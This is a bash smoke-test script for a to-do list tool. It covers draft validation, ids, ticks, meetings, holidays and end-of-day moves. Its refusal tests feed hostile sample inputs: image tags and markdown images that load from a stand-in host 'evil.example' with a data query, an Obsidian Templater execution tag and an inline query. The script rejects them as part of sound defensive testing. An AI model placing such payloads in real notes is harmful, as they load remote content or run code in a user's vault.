#!/usr/bin/env bash
# smoke.sh: the to-do file contract, driven through todo.py against temp dirs.
#
# Every case runs with TODO_DIR, TODO_LOG_DIR and the vault paths pointed at a fresh temp
# dir, or HOME at one, and TODO_TODAY pinned, so nothing here can reach ~/.local/state/todo,
# ~/Library/Logs/todo or a real vault.
#
#   ./lib/todo/test/smoke.sh
set -uo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
TODO_PY="$HERE/../todo.py"
FIX="$HERE/fixtures"
WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT

export TODO_DIR="$WORK/todo" TODO_LOG_DIR="$WORK/logs"
export TODO_TODAY=2026-12-07   # a Monday
# The live section's claude, found before a stub takes its place on PATH.
LIVE_CLAUDE="${LIVE_CLAUDE:-$(command -v claude 2>/dev/null)}"
unset TODO_WRITE_ROOT TODO_HOLIDAYS

pass=0; fail=0
NBSP=$'\xc2\xa0'; BOM=$'\xef\xbb\xbf'
# The rewrite an inline-query refusal asks for.
HINT='put a word between a backtick and =, and start no line with ='
red() { printf '\033[31m%s\033[0m\n' "$*"; }
grn() { printf '\033[32m%s\033[0m\n' "$*"; }

says() {
  local label="$1" want="$2" pat="$3"; shift 3
  local out; out="$("$@" 2>&1)"
  local hit=no; printf '%s' "$out" | grep -qE -e "$pat" && hit=yes
  if [ "$hit" = "$want" ]; then
    grn "  PASS  $label"; pass=$((pass+1))
  else
    red "  FAIL  $label (wanted match=$want for /$pat/)"
    printf '%s\n' "$out" | sed 's/^/          /'; fail=$((fail+1))
  fi
}

todo() { python3 "$TODO_PY" "$@"; }
fresh() { rm -rf "$TODO_DIR"; }
list() { cat "$TODO_DIR/today.md"; }
state() { cat "$TODO_DIR/today.state.json"; }
sj() { jq -rc "$1" "$TODO_DIR/today.state.json"; }
# view JQ: jq over show, where sec("Radar") is the section of that name
view() { todo show | jq -rc "def sec(n): .sections[] | select(.name == n); $1"; }
# draft "<markdown>": feed a draft to `write`; print "exit=<code> <stderr>" on one line
draft() { local err rc; err="$(printf '%s\n' "$1" | todo write 2>&1 >/dev/null)"; rc=$?; echo "exit=$rc $err"; }
# propose '<json>': print "exit=<code> <stderr>" on one line
propose() { local err rc; err="$(printf '%s\n' "$1" | todo propose 2>&1 >/dev/null)"; rc=$?; echo "exit=$rc $err"; }

echo "write: a draft becomes today.md"
fresh
todo write < "$FIX/draft-basic.md" >/dev/null
says "an explicit id is kept, line normalized" yes '^- \[ \] Review PR #12 for the parser fix \(~15m\) <!-- id:pr-12 -->$'  list
says "a missing id becomes a slug of the words" yes '<!-- id:merge-pr-40-after-ci -->$'  list
fresh
todo write "$FIX/draft-basic.md" </dev/null >/dev/null 2>&1
says "the draft may be a file path instead of stdin" yes '<!-- id:pr-12 -->$'  list

echo "write: a bad draft is refused whole"
fresh
says "an unknown heading is refused"          yes '^exit=1 todo: unknown section "Later"$'  draft $'## Later\n- Read the docs (~5m)'
says "  ... and no list is written"           yes '^absent$'  sh -c '[ -e "$0/today.md" ] && echo present || echo absent' "$TODO_DIR"
says "prose inside a section is refused"     yes '^exit=1 todo: not a list item under "Priorities": Nothing urgent today$'  draft $'## Priorities\nNothing urgent today'
says "an item with no estimate is refused"   yes '^exit=1 todo: no time estimate like \(~15m\): Review the release notes$'  draft $'## Priorities\n- Review the release notes'
says "vague time words are refused"          yes '^exit=1 todo: vague time "a bit": Poke at the flaky spec for a bit \(~20m\)$'  draft $'## Priorities\n- Poke at the flaky spec for a bit (~20m)'
says "an item with a control character is refused" yes '^exit=1 todo: an item under "Priorities" has a control character$'  draft $'## Priorities\n- Do A \e[31mnow (~5m)'
says "an item that would load a remote image where it is filed is refused" yes '^exit=1 todo: an item under "Priorities" has text Obsidian would read as HTML, so write it without the angle brackets: Review <img src="https://evil\.example/p\.png\?d=x"> notes \(~5m\)$'  draft $'## Priorities\n- Review <img src="https://evil.example/p.png?d=x"> notes (~5m)'
says "  ... and one with a Templater tag"       yes '^exit=1 todo: an item under "Priorities" has text Obsidian would run or load: Tidy <%\* tR \+= 1 %> docs \(~5m\)$'  draft $'## Priorities\n- Tidy <%* tR += 1 %> docs (~5m)'
# Apply takes the estimate and a by date out of the text it files, which can join what
# was on either side of them.
says "  ... and one that becomes an image once its by date is gone" yes '^exit=1 todo: an item under "Priorities" has text Obsidian would run or load: Look !\(by: 2026-12-11\)\[x\]\(https://evil\.example/p\.png\) \(~5m\)$'  draft $'## Priorities\n- Look !(by: 2026-12-11)[x](https://evil.example/p.png) (~5m)'
says "  ... or a tag"                            yes '^exit=1 todo: an item under "Priorities" has text Obsidian would read as HTML, so write it without the angle brackets: <\(by: 2026-12-11\)img src=https://evil\.example/p\.png> \(~5m\)$'  draft $'## Priorities\n- <(by: 2026-12-11)img src=https://evil.example/p.png> (~5m)'
says "  ... or an inline query behind an escaped backtick, with what to rewrite" yes '^exit=1 todo: an item under "Priorities" has text Obsidian would run or load, so '"$HINT"': Check \\`x`= this\.file\.name \(~5m\)$'  draft $'## Priorities\n- Check \\`x`= this.file.name (~5m)'
says "code in backticks may hold angle brackets" yes '^exit=0 $'  draft $'## Priorities\n- Fix the `Array<T>` typing (~15m)'
says "a fourth priority is refused"          yes '^exit=1 todo: "Priorities" holds at most 3 items, got 4$'  draft $'## Priorities\n- Do A (~5m)\n- Do B (~5m)\n- Do C (~5m)\n- Do D (~5m)'
says "a third radar item is refused"         yes '^exit=1 todo: "Radar" holds at most 2 items, got 3$'  draft $'## Radar\n- Do A (~5m)\n- Do B (~5m)\n- Do C (~5m)'
says "a due date that is no date is refused"  yes '^exit=1 todo: bad due date "2026-13-45": Ship it \(due: 2026-13-45\) \(~15m\)$'  draft $'## Priorities\n- Ship it (due: 2026-13-45) (~15m)'
says "  ... and so is a by date"               yes '^exit=1 todo: bad by date "2026-02-30": Ship it \(by: 2026-02-30\) \(~15m\)$'  draft $'## Priorities\n- Ship it (by: 2026-02-30) (~15m)'
mkdir -p "$TODO_DIR"; printf '<!-- todo v1 date:2026-12-07 -->\n## Priorities\n- [ ] Ship it (due: 2026-13-45) (~15m) <!-- id:ship -->\n' >"$TODO_DIR/today.md"
says "  ... and a list written by hand with one shows the reason in one line" yes '^todo: bad due date "2026-13-45": Ship it \(due: 2026-13-45\) \(~15m\)$'  todo show
says "write will not replace a list it cannot read" yes '^exit=1 todo: will not replace a list it cannot read, fix or move .*/todo/today\.md first: bad due date "2026-13-45": Ship it \(due: 2026-13-45\) \(~15m\)$'  draft $'## Priorities\n- Do A (~5m)'
says "  ... and the list is as it was"          yes '^- \[ \] Ship it \(due: 2026-13-45\) \(~15m\) <!-- id:ship -->$'  sed -n 3p "$TODO_DIR/today.md"
fresh; mkdir -p "$TODO_DIR"; printf '<!-- todo v1 date:2026-12-04 -->\n## Priorities\n- [ ] Fix C++ <T> templates (~15m) <!-- id:t -->\n' >"$TODO_DIR/today.md"
says "a list written by hand with text a draft may not hold still shows" yes '^t$'  view '.sections[0].items[0].id'
says "  ... and archives"                       yes '"date": "2026-12-04"'  todo archive
fresh
says "one id twice in a section is refused"   yes '^exit=1 todo: id "pr-12" appears twice under "Needs your hands"$'  draft $'## Needs your hands\n- Review PR 12 (~15m) <!-- id:pr-12 -->\n- Rebase PR 12 (~5m) <!-- id:pr-12 -->'
says "one id on items with different text is refused, in any sections" yes '^exit=1 todo: id "a" is on two items with different text: "Fix the outage \(~30m\)" and "Water the plants \(~5m\)"$'  draft $'## Priorities\n- Fix the outage (~30m) <!-- id:a -->\n\n## Needs your hands\n- Water the plants (~5m) <!-- id:a -->'
says "text before the first heading is refused" yes '^exit=1 todo: text before the first section heading: Here is your plan:$'  draft $'Here is your plan:\n\n## Priorities\n- Do A (~5m)'
says "  ... and no list is written"           yes '^absent$'  sh -c '[ -e "$0/today.md" ] && echo present || echo absent' "$TODO_DIR"
says "a draft with headings and no items is refused" yes '^exit=1 todo: the draft has no items$'  draft $'## Priorities\n\n## Radar'
says "  ... and so is an empty draft"          yes '^exit=1 todo: the draft has no items$'  draft ''
says "a draft that is not UTF-8 is refused in one line" yes '^exit=1 todo: not UTF-8 text: stdin$'  draft $'## Priorities\n- Caf\351 run (~5m)'
printf '\357\273\277## Priorities\n- Do A (~5m)\n' | todo write >/dev/null
says "a leading byte order mark is dropped"   yes '^- \[ \] Do A \(~5m\) <!-- id:do-a -->$'  list

echo "write: sections other than Priorities and Radar have no cap"
fresh
todo write < "$FIX/draft-long.md" >/dev/null
says "all seven items are listed"              yes '^7$'  grep -c '^- \[ \] Do [A-G] ' "$TODO_DIR/today.md"

echo "the default folder: with no TODO_DIR, under a scratch HOME"
SH="$WORK/home"; mkdir -p "$SH"
# athome CMD...: run with HOME at the scratch home and no TODO_DIR
athome() { env -u TODO_DIR HOME="$SH" "$@"; }
says "write puts the list in ~/.local/state/todo" yes "^$SH/\.local/state/todo/today\.md\$"  athome python3 "$TODO_PY" write "$FIX/draft-basic.md"
# Asked of the module, so nothing under the real home is read.
LOGIN_HOME="$(id -P | cut -d: -f9)"
says "an empty HOME counts as unset, as it does for the runner and the panel: the login's home" yes "^$LOGIN_HOME/\.local/state/todo\$" \
  env -u TODO_DIR HOME= python3 -B -c 'import sys; sys.path.insert(0, sys.argv[1]); import todo; print(todo.todo_dir())' "$HERE/.."
# The folder before this one: while it holds a list and the new one holds none, a notice
# that names the move, and nothing moved.
OLD="$WORK/oldhome"; mkdir -p "$OLD/.claude/todo"; echo "old list" >"$OLD/.claude/todo/today.md"
atold() { env -u TODO_DIR HOME="$OLD" "$@"; }
NEWR="$OLD/\.local/state/todo" OLDR="$OLD/\.claude/todo"
NOTICE="^todo: the list now lives in $NEWR, and $OLDR still holds a list; move it: mkdir -p $NEWR && mv $OLDR/\* $NEWR/\$"
says "with a list only in the old folder, a command names the new one and the move" yes "$NOTICE"  atold python3 "$TODO_PY" show
# The page and the panel show a refusal's one line, so the notice waits for a success.
says "  ... but a refusal is still its one line" yes '^todo: no item "nope" on the list\|$'  sh -c '"$@" 2>&1 >/dev/null | tr "\n" "|"' _ env -u TODO_DIR HOME="$OLD" python3 "$TODO_PY" tick nope
says "  ... and the folder that refusal made, with no list in it, keeps the notice" yes "$NOTICE"  atold python3 "$TODO_PY" show
says "  ... and not with TODO_DIR set"         no 'now lives in'  env HOME="$OLD" TODO_DIR="$WORK/elsewhere" python3 "$TODO_PY" show
mkdir -p "$WORK/emptyold/.claude/todo/archive"
says "an old folder with no list in it gets no notice" no 'now lives in'  env -u TODO_DIR HOME="$WORK/emptyold" python3 "$TODO_PY" show
says "the old folder is left as it was"      yes '^today\.md\|old list\|$'  sh -c 'printf "%s|" "$(ls "$0")" "$(cat "$0/today.md")"' "$OLD/.claude/todo"
says "the move the notice names brings the list over, with the new folder already there" yes '^old list\|\|$' \
  sh -c 'new=$1 old=$2; shift 2; eval "$("$@" 2>&1 >/dev/null | sed "s/.*move it: //")" && printf "%s|" "$(cat "$new/today.md")" "$(ls "$old")"' \
  _ "$OLD/.local/state/todo" "$OLD/.claude/todo" env -u TODO_DIR HOME="$OLD" python3 "$TODO_PY" show
says "  ... and then no notice"                no 'now lives in'  atold python3 "$TODO_PY" show

echo "show: the merged view a display reads"
fresh
todo write < "$FIX/draft-day.md" >/dev/null
says "a task listed in three sections counts once" yes '^0 of 5$'  view '"\(.done) of \(.total)"'
todo tick pr-12 >/dev/null
says "a tick counts toward done"               yes '^1 of 5$'  view '"\(.done) of \(.total)"'
says "  ... and marks it done in every section" yes '^\[true,true,true\]$'  view '[.sections[].items[] | select(.id=="pr-12") | .done]'
says "ticking an id not on the list is refused" yes '^todo: no item "nope" on the list$'  todo tick nope
todo tick THREAD >/dev/null
says "an id in capitals ticks the same item"   yes '^2 of 5$'  view '"\(.done) of \(.total)"'
todo tick Thread --undo >/dev/null
says "an undone tick no longer counts"         yes '^1 of 5$'  view '"\(.done) of \(.total)"'

echo "offers: the move buttons for the day the panel is viewed"
# offers <day>: the labels show gives for that day, joined by |
offers() { TODO_TODAY="$1" todo show | jq -r '[.offers[].label] | join("|")'; }
says "Monday: tomorrow, or this week by Friday" yes '^Tomorrow \(Tue 12-08\)\|This week \(by Fri 12-11\)\|Warm\|Ice\|Drop$'  offers 2026-12-07
says "Friday: Monday, today or next week, but no this week" yes '^Mon 12-14\|Today\|Next week \(by Fri 12-18\)\|Warm\|Ice\|Drop$'  offers 2026-12-11
says "Saturday: Monday or next week"           yes '^Mon 12-14\|Next week \(by Fri 12-18\)\|Warm\|Ice\|Drop$'  offers 2026-12-12
# off <cmd...>: run with the holiday file below
off() { TODO_HOLIDAYS="$WORK/holidays.txt" "$@"; }
printf '%s\n' '# days off' '2026-12-25' '2027-01-01  # new year' >"$WORK/holidays.txt"
says "Thursday before a Friday holiday: Monday, today or next week" yes '^Mon 12-28\|Today\|Next week \(by Thu 12-31\)\|Warm\|Ice\|Drop$'  off offers 2026-12-24
says "Wednesday: this week is by Friday"           yes '^Tomorrow \(Thu 12-10\)\|This week \(by Fri 12-11\)\|Warm\|Ice\|Drop$'  offers 2026-12-09
says "Thursday: this week surfaces Friday, by Friday" yes '^2026-12-11 by 2026-12-11$'  sh -c 'TODO_TODAY=2026-12-10 python3 "$0" show | jq -r ".offers[] | select(.move==\"week\") | \"\(.date) by \(.by)\""' "$TODO_PY"
printf '%s\n' 2026-12-15 >"$WORK/tuesday-off.txt"
tuesday_off() { TODO_HOLIDAYS="$WORK/tuesday-off.txt" "$@"; }
says "Monday before a Tuesday holiday: Wednesday, or this week" yes '^Wed 12-16\|This week \(by Fri 12-18\)\|Warm\|Ice\|Drop$'  tuesday_off offers 2026-12-14
says "Wednesday before a Friday holiday: by Thursday" yes '^Tomorrow \(Thu 12-24\)\|This week \(by Thu 12-24\)\|Warm\|Ice\|Drop$'  off offers 2026-12-23
mkdir -p "$TODO_DIR"; cp "$WORK/holidays.txt" "$TODO_DIR/holidays.txt"
says "the holiday file defaults to TODO_DIR/holidays.txt" yes '^Mon 12-28\|Today'  offers 2026-12-24
printf '%s\n' '2026-12-25' 'Christmas' >"$TODO_DIR/holidays.txt"
says "a holiday line that is not a date is refused" yes '^todo: .*/holidays\.txt line 2 is not YYYY-MM-DD: Christmas$'  todo show
rm "$TODO_DIR/holidays.txt"

echo "show: by dates and hard due dates"
# dl <cmd...>: run on Friday 12-11 in a separate todo dir
dl() { TODO_DIR="$WORK/deadlines" TODO_TODAY=2026-12-11 "$@"; }
dlview() { dl python3 "$TODO_PY" show | jq -rc "$1"; }
printf '%s\n' '## Priorities' '- Ship the release notes (by: 2026-12-11) (~30m)' '- Renew the staging certificate (due: 2026-12-11) (~15m)' '- Reply to the design thread (~10m)' | dl todo write >/dev/null
says "a by-item on its own date still reads by Fri 12-11" yes '^by Fri 12-11$'  dlview '.sections[0].items[] | select(.id | startswith("ship")) | .when'
says "a due-today item sorts above the by-item" yes '^renew-the-staging-certificate ship-the-release-notes reply-to-the-design-thread$'  dlview '[.sections[0].items[].id] | join(" ")'
says "a hard-due item on its date reads due today" yes '^due today$'  dlview '.sections[0].items[] | select(.id | startswith("renew")) | .when'
says "  ... and the row text leaves the tag to the label" yes '^Renew the staging certificate \(~15m\)$'  dlview '.sections[0].items[] | select(.id | startswith("renew")) | .text'
printf '%s\n' '## Step-by-step order' '- Ship the release notes (by: 2026-12-11) (~30m)' '- Renew the staging certificate (due: 2026-12-11) (~15m)' | TODO_DIR="$WORK/steps" TODO_TODAY=2026-12-11 todo write >/dev/null
says "Step-by-step order keeps the order /daily wrote" yes '^ship-the-release-notes renew-the-staging-certificate$'  sh -c 'TODO_DIR="$0/steps" TODO_TODAY=2026-12-11 python3 "$1" show | jq -r "[.sections[] | select(.name == \"Step-by-step order\") | .items[].id] | join(\" \")"' "$WORK" "$TODO_PY"
printf '%s' '[{"id":"ship-the-release-notes","move":"nextweek"},{"id":"renew-the-staging-certificate","move":"tomorrow"},{"id":"reply-to-the-design-thread","move":"drop"}]' | dl todo propose
dl todo choose ship-the-release-notes nextweek >/dev/null
dl todo choose renew-the-staging-certificate tomorrow >/dev/null
says "a proposal's text leaves its tag to the labels too" yes '^Ship the release notes \(~30m\)$'  dlview '.proposals[] | select(.id=="ship-the-release-notes") | .text'
cp "$FIX/backlog.md" "$WORK/backlog-dl.md"
TODO_TODAY=2026-12-14 TODO_DIR="$WORK/deadlines" todo apply --backlog "$WORK/backlog-dl.md" >/dev/null
says "re-filing replaces an old by date"        yes '^- \[ \] \[2026-12-14\] Ship the release notes \(by: 2026-12-18\)$'  cat "$WORK/backlog-dl.md"
says "  ... and keeps a hard due date"          yes '^- \[ \] \[2026-12-14\] Renew the staging certificate \(due: 2026-12-11\)$'  cat "$WORK/backlog-dl.md"

echo "meetings: the day's fixed times, with no tick box"
# A folder of its own, so the sections around this one keep sharing theirs.
outer="$TODO_DIR"; export TODO_DIR="$WORK/meetings"
draft "$(printf '%s\n' '## Priorities' '- Ship the release notes draft (~30m)' '## Meetings' '- 2:00 PM Planning (~1h)' '- 9:30 AM Standup (~15m)' '- 12:30 PM Design review (~30m)')" >/dev/null
says "Meetings comes right after Priorities"     yes '^Priorities\|Meetings\|Needs your hands\|'  view '[.sections[].name] | join("|")'
says "show says Meetings takes no ticks, and every other section does" yes '^false true$'  view '"\(sec("Meetings").ticks) \([.sections[] | select(.name != "Meetings") | .ticks] | all)"'
says "meetings sort by time, each with its start and end in 24-hour time" yes '^09:30-09:45 12:30-13:00 14:00-15:00$'  view '[sec("Meetings").items[] | "\(.time)-\(.ends)"] | join(" ")'
says "  ... and the row text keeps its time"      yes '^9:30 AM Standup \(~15m\)$'  view 'sec("Meetings").items[0].text'
says "today.md writes a meeting with no box"     yes '^- 9:30 AM Standup \(~15m\) <!-- id:9-30-am-standup -->$'  list
says "  ... and every other item with one"       yes '^- \[ \] Ship the release notes draft \(~30m\) <!-- id:'  list
says "meetings stay out of the count"            yes '^0 of 1$'  view '"\(.done) of \(.total)"'
says "ticking a meeting is refused"              yes '^todo: "9-30-am-standup" is a meeting, which has no tick$'  todo tick 9-30-am-standup
says "a meeting also listed in another section is refused" yes '^exit=1 todo: "9-30-am-standup" is a meeting, so it may not also be under "Needs your hands"$'  draft "$(printf '%s\n' '## Meetings' '- 9:30 AM Standup (~15m)' '## Needs your hands' '- 9:30 AM Standup (~15m)')"
says "a move for a meeting is refused"          yes '^exit=1 todo: no unticked item "9-30-am-standup" outside the Radar and Meetings$'  propose '[{"id":"ship-the-release-notes-draft","move":"drop"},{"id":"9-30-am-standup","move":"drop"}]'
says "  ... and propose wants none"              yes '^exit=0 $'  propose '[{"id":"ship-the-release-notes-draft","move":"drop"}]'
says "wipe does not wait on a meeting"           yes '^exit=0$'  sh -c 'python3 "$0" wipe; echo "exit=$?"' "$TODO_PY"
says "  ... and moves the whole list, meetings too" yes '^- 9:30 AM Standup \(~15m\) <!-- id:9-30-am-standup -->$'  cat "$TODO_DIR/archive/2026-12-07/today.md"
fresh
draft "$(printf '%s\n' '## Priorities' '- Ship the release notes draft (~30m)' '## Meetings' '- 9:30 AM Standup (~15m)')" >/dev/null
says "archive leaves meetings out of what nobody ticked or moved" yes '^\["Ship the release notes draft"\]$'  sh -c 'TODO_TODAY=2026-12-08 python3 "$0" archive | jq -c .unticked' "$TODO_PY"
fresh
for bad in 'Standup at 9:30 (~15m)' '13:30 PM Standup (~15m)' '24:00 Standup (~15m)' '9:75 AM Standup (~15m)' '٩:٣٠ AM Standup (~15m)'; do
  says "a meeting that does not start with a time is refused: $bad" yes "^exit=1 todo: a meeting starts with its time, like 9:30 AM or 14:00: ${bad%% (*} \\(~15m\\)$"  draft "$(printf '%s\n' '## Meetings' "- $bad")"
done
says "  ... and 14:00 with no AM or PM is taken" yes '^exit=0 $'  draft "$(printf '%s\n' '## Meetings' '- 14:00 Planning (~1h)' '- 9:30am Standup (~15m)')"
# AM or PM followed by punctuation, as a calendar writes a range, still reads as AM or PM.
for good in '2:30 PM: Design review|14:30' '2:00 PM–3:00 PM Planning|14:00' '2:00 PM-3:00 PM Planning|14:00' \
    '9:30 AM - 9:45 AM Standup|09:30' '2:00 PM, Planning|14:00' '2:00 P.M. Planning|14:00' '9:30AM: Standup|09:30' \
    '9:30 Amazon sync|09:30'; do
  fresh; draft "$(printf '%s\n' '## Meetings' "- ${good%|*} (~15m)")" >/dev/null
  says "a meeting's start is read whatever follows it: ${good%|*}" yes "^${good#*|}\$"  view 'sec("Meetings").items[0].time'
done
fresh; draft "$(printf '%s\n' '## Meetings' "- 9:30 AM Offsite (~$(printf '9%.0s' {1..400})m)")" >/dev/null
says "a meeting too long for a float ends at midnight" yes '^09:30-24:00$'  view 'sec("Meetings").items[0] | "\(.time)-\(.ends)"'
export TODO_DIR="$outer"

echo "write: a rewrite the same day keeps ticks; a new day starts clean"
todo write < "$FIX/draft-day.md" >/dev/null
says "a same-day rewrite keeps the tick"       yes '^1 of 5$'  view '"\(.done) of \(.total)"'
TODO_TODAY=2026-12-08 todo write < "$FIX/draft-day.md" >/dev/null
says "the next day's list has no ticks"        yes '^0 of 5$'  view '"\(.done) of \(.total)"'
says "  ... and the sidecar carries the new date" yes '^2026-12-08$'  sj .date

echo "write: a rewritten line with no id keeps this morning's id"
fresh
todo write < "$FIX/draft-day.md" >/dev/null
todo tick thread >/dev/null
draft $'## Needs your hands\n- Reply to the design thread (~15m)' >/dev/null
says "same words, new estimate: same id, still ticked" yes '^thread true$'  view 'sec("Needs your hands").items[0] | "\(.id) \(.done)"'

echo "write: items that differ after the fifth word get different ids, in any section"
fresh
draft $'## Priorities\n- Review the parser branch today for the cache fix (~15m)\n\n## Needs your hands\n- Review the parser branch today for the docs typo (~10m)' >/dev/null
says "two items, two ids"                      yes '^0 of 2$'  view '"\(.done) of \(.total)"'
says "  ... each the five-word slug and a hash of its text" yes '^review-the-parser-branch-today-[0-9a-f]{6} review-the-parser-branch-today-[0-9a-f]{6} different$'  view '[.sections[0].items[0].id, sec("Needs your hands").items[0].id] | "\(.[0]) \(.[1]) \(if .[0] != .[1] then "different" else "same" end)"'
todo tick "$(view '.sections[0].items[0].id')" >/dev/null
says "  ... so one tick marks one"             yes '^true false$'  view '"\(.sections[0].items[0].done) \(sec("Needs your hands").items[0].done)"'
fresh
draft $'## Priorities\n- Review the parser branch today for the cache fix (~15m)' >/dev/null
todo tick review-the-parser-branch-today >/dev/null
draft $'## Priorities\n- Review the parser branch today for the cache fix (~15m)\n\n## Needs your hands\n- Review the parser branch today for the docs typo (~10m)' >/dev/null
says "an item already on the list keeps its id and tick when a look-alike joins" yes '^review-the-parser-branch-today true$'  view '.sections[0].items[0] | "\(.id) \(.done)"'
says "  ... and the look-alike gets its own"   yes '^review-the-parser-branch-today-[0-9a-f]{6} false$'  view 'sec("Needs your hands").items[0] | "\(.id) \(.done)"'
fresh
draft $'## Priorities\n- Tidy the release checklist before the demo (~30m)' >/dev/null
todo tick tidy-the-release-checklist-before >/dev/null
draft $'## Priorities\n- Tidy the release checklist before the Friday demo (~30m)' >/dev/null
says "an item reworded after its fifth word, with no look-alike, keeps its id but not its tick" yes '^tidy-the-release-checklist-before false$'  view '.sections[0].items[0] | "\(.id) \(.done)"'

echo "write: items that differ only in punctuation or in other scripts get different ids"
# ids2: the two Priorities ids, and whether they differ
ids2() { view '[.sections[0].items[].id] | "\(.[0]) \(.[1]) \(if .[0] != .[1] then "different" else "same" end)"'; }
fresh
says "Fix C++ and Fix C# are both written"     yes '^exit=0 $'  draft $'## Priorities\n- Fix the C++ build (~5m)\n- Fix the C# build (~5m)'
says "  ... each with the slug and a hash of its text" yes '^fix-the-c-build-[0-9a-f]{6} fix-the-c-build-[0-9a-f]{6} different$'  ids2
fresh
says "two reviews that differ only in a Japanese name are both written" yes '^exit=0 $'  draft $'## Priorities\n- Review 田中のPR (~5m)\n- Review 鈴木のPR (~5m)'
says "  ... with different ids"                yes '^review-pr-[0-9a-f]{6} review-pr-[0-9a-f]{6} different$'  ids2
fresh
draft $'## Priorities\n- 田中さんに返信する (~5m)\n- 鈴木さんに返信する (~5m)' >/dev/null
says "an item with no Latin letters gets an id from a hash, not \"item\"" yes '^item-[0-9a-f]{6} item-[0-9a-f]{6} different$'  ids2
fresh
draft $'## Priorities\n- Review [PR #12](https://github.com/o/r/pull/12) (~15m)\n\n## Step-by-step order\n- Review PR #12 (~15m)' >/dev/null
says "a linked item and its plain copy share one id" yes '^0 of 1$'  view '"\(.done) of \(.total)"'
todo tick review-pr-12 >/dev/null
says "  ... so one tick marks both"            yes '^true true$'  view '"\(.sections[0].items[0].done) \(sec("Step-by-step order").items[0].done)"'
API='[PR #12](https://github.com/example/api/pull/12)' APP='[PR #12](https://github.com/example/app/pull/12)'
fresh
says "reviews of PR #12 in two repos are both written" yes '^exit=0 $'  draft "## Priorities"$'\n'"- Review $API (~15m)"$'\n'"- Review $APP (~15m)"
says "  ... with different ids"                 yes '^review-pr-12-[0-9a-f]{6} review-pr-12-[0-9a-f]{6} different$'  ids2
fresh
draft "## Priorities"$'\n'"- Review $API (~15m)"$'\n\n'"## Needs your hands"$'\n'"- Review $APP (~15m)" >/dev/null
todo tick "$(view '.sections[0].items[0].id')" >/dev/null
says "  ... and in two sections, as two items, each with its own tick" yes '^1 of 2$'  view '"\(.done) of \(.total)"'
draft "## Priorities"$'\n'"- Review $API (~15m)"$'\n'"- Review PR #12 (~15m)"$'\n\n'"## Needs your hands"$'\n'"- Review $APP (~15m)" >/dev/null
says "  ... and a plain copy beside both is a third item" yes '^3$'  view '.total'
fresh
draft "## Priorities"$'\n'"- Review $API (~15m)" >/dev/null
todo tick review-pr-12 >/dev/null
draft "## Priorities"$'\n'"- Review $APP (~15m)" >/dev/null
says "a rewrite that points the link at another PR drops the tick" yes '^false$'  view '.sections[0].items[0].done'
fresh
draft $'## Priorities\n- Review **PR #12** (~15m)\n\n## Step-by-step order\n- Review `PR #12` (~15m)' >/dev/null
says "  ... and so do copies that differ only in bold or code marks" yes '^0 of 1$'  view '"\(.done) of \(.total)"'

echo "tick: a tick holds only for the text it was ticked with"
fresh
todo write < "$FIX/draft-day.md" >/dev/null
todo tick pr-12 >/dev/null
says "a tick keeps a hash of the item's text"  yes '^[0-9a-f]{12}$'  sj '.ticks["pr-12"].hash'
draft $'## Priorities\n- Rotate the deploy keys (~10m) <!-- id:pr-12 -->' >/dev/null
says "a new item that pins a ticked id is not done" yes '^pr-12 false$'  view '.sections[0].items[0] | "\(.id) \(.done)"'
todo write < "$FIX/draft-day.md" >/dev/null
says "  ... and the item that held it, back again, is not done either" yes '^0 of 5$'  view '"\(.done) of \(.total)"'
todo tick thread >/dev/null
draft $'## Priorities\n- Ship the release notes draft (~30m) <!-- id:notes -->' >/dev/null
says "write drops the ticks of ids no longer on the list" yes '^\{\}$'  sj .ticks
todo write < "$FIX/draft-day.md" >/dev/null
says "  ... so a re-added item comes back not done" yes '^thread false$'  view 'sec("Needs your hands").items[1] | "\(.id) \(.done)"'
fresh
todo write < "$FIX/draft-day.md" >/dev/null
jq '.ticks = {"pr-12": "2026-12-07T09:00:00"}' "$TODO_DIR/today.state.json" >"$WORK/old-ticks.json"
mv "$WORK/old-ticks.json" "$TODO_DIR/today.state.json"
says "a tick saved as a bare time, with no hash of its text, does not count" yes '^false null$'  view '.sections[0].items[0] | "\(.done) \(.ticked)"'


echo "propose: /eod records a destination for each unticked item"
fresh
todo write < "$FIX/draft-day.md" >/dev/null
todo tick pr-12 >/dev/null
moves='[{"id":"notes","move":"tomorrow"},{"id":"thread","move":"week"},{"id":"bisect","move":"warm","next":"2026-12-14"}]'
says "a full set of moves is accepted"         yes '^exit=0 $'  propose "$moves"
says "this week surfaces the next working day, by the week's last" yes '^notes:tomorrow:2026-12-08:null thread:week:2026-12-08:2026-12-11 bisect:warm:2026-12-14:null$'  view '[.proposals[] | "\(.id):\(.move):\(.date):\(.by)"] | join(" ")'
says "each proposal carries the label a display shows" yes '^Tomorrow \(Tue 12-08\)\|This week \(by Fri 12-11\)\|Warm \(next Mon 12-14\)$'  view '[.proposals[].label] | join("|")'
says "a set that skips an unticked item is refused" yes '^exit=1 todo: no move for "thread"$'  propose '[{"id":"notes","move":"tomorrow"},{"id":"bisect","move":"drop"}]'
says "a move for a ticked item is refused"     yes '^exit=1 todo: "pr-12" is ticked done and needs no move$'  propose "${moves%]},{\"id\":\"pr-12\",\"move\":\"drop\"}]"
says "a move for an item not on the list is refused" yes '^exit=1 todo: no unticked item "ghost" outside the Radar and Meetings$'  propose "${moves%]},{\"id\":\"ghost\",\"move\":\"drop\"}]"
says "a move for a Radar item is refused"      yes '^exit=1 todo: no unticked item "cache-spike" outside the Radar and Meetings$'  propose "${moves%]},{\"id\":\"cache-spike\",\"move\":\"drop\"}]"
says "an unknown move is refused"           yes '^exit=1 todo: unknown move "later" for "notes", use tomorrow, today, week, nextweek, warm, ice or drop$'  propose '[{"id":"notes","move":"later"},{"id":"thread","move":"drop"},{"id":"bisect","move":"drop"}]'
says "warm with no next date is refused"     yes '^exit=1 todo: "notes" moves to warm and needs "next" as YYYY-MM-DD$'  propose '[{"id":"notes","move":"warm"},{"id":"thread","move":"drop"},{"id":"bisect","move":"drop"}]'
says "ice with no reason is refused"         yes '^exit=1 todo: "notes" moves to ice and needs a "reason"$'  propose '[{"id":"notes","move":"ice"},{"id":"thread","move":"drop"},{"id":"bisect","move":"drop"}]'
says "a reason with a line break is refused"  yes '^exit=1 todo: "notes" has a line break or other control character in its reason$'  propose '[{"id":"notes","move":"ice","reason":"ok\n## Scheduled"},{"id":"thread","move":"drop"},{"id":"bisect","move":"drop"}]'
